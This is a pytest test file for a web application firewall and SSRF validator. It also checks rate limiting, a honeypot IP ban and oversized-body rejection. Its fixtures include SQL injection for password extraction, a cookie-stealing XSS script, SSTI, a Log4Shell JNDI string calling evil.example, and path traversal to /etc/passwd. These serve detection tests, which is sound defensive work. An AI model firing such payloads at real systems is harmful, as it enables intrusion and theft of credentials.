import pytest
from backend.security import validate_public_target_url
from waf_shield.rate_limiter import SlidingWindowRateLimiter
from waf_shield.rules import inspect_request_payload

@pytest.mark.parametrize(
    "blocked_url",
    [
        "http://127.0.0",
        "http://localhost/secret",
        "http://169.254.169",
        "http://10.0.0",
        "http://192.168.1",
        "ftp://https://example.com",
    ],
)
def test_ssrf_blocks_private_and_non_http_targets(blocked_url: str):
    with pytest.raises(ValueError):
        validate_public_target_url(blocked_url)

def test_ssrf_allows_valid_public_https_url():
    cleaned = validate_public_target_url("https://example.com")
    assert cleaned == "https://example.com"

@pytest.mark.parametrize(
    ("path", "query", "body", "expected_type"),
    [
        ("/search", "q=1' UNION SELECT username,password FROM users--", "", "SQL_INJECTION"),
        ("/comment", "", "<script>alert(document.cookie)</script>", "XSS_ATTACK"),
        ("/api/render", "tpl={{7*7}}", "", "SSTI_INJECTION"),
        ("/login", "", "${jndi:ldap://evil.example/a}", "LOG4SHELL_JNDI"),
        ("/download", "file=../../../../etc/passwd", "", "PATH_TRAVERSAL"),
        ("/redirect", "url=http://169.254.169", "", "SSRF_PROBE"),
    ],
)
def test_waf_detects_modern_attack_payloads(path: str, query: str, body: str, expected_type: str):
    match = inspect_request_payload(path=path, query_string=query, headers={}, body_text=body)
    assert match is not None
    assert match.attack_type == expected_type

def test_waf_blocks_unicode_nfkc_homoglyph_evasion():
    fullwidth_sqli = "1＇ UNION SELECT password FROM admin--"
    match = inspect_request_payload(path="/items", query_string=f"id={fullwidth_sqli}", headers={})
    assert match is not None
    assert match.attack_type == "SQL_INJECTION"

def test_waf_allows_benign_traffic():
    match = inspect_request_payload(
        path="/products/security-suite",
        query_string="category=enterprise&page=2",
        headers={"user-agent": "Mozilla/5.0"},
        body_text='{"plan": "pro"}',
    )
    assert match is None

def test_sliding_window_rate_limiter_blocks_burst():
    limiter = SlidingWindowRateLimiter(max_requests=2, window_seconds=60)
    assert limiter.check_ip("203.0.113.10").allowed is True
    assert limiter.check_ip("203.0.113.10").allowed is True
    blocked = limiter.check_ip("203.0.113.10")
    assert blocked.allowed is False
    assert blocked.retry_after_seconds >= 1

def test_honeypot_probe_triggers_automatic_ip_ban(client):
    attacker_headers = {"X-Forwarded-For": "198.51.100.42"}
    res1 = client.get("/shield/.env", headers=attacker_headers)
    assert res1.status_code == 403
    assert res1.json()["attack_type"] == "HONEYPOT_TRAP"

    res2 = client.get("/shield/index.html", headers=attacker_headers)
    assert res2.status_code == 403
    assert res2.json()["attack_type"] == "IP_BANNED"

def test_waf_rejects_oversized_payload_dos(client):
    oversized_body = "A" * 1_100_000
    res = client.post("/shield/upload", content=oversized_body)
    assert res.status_code == 413
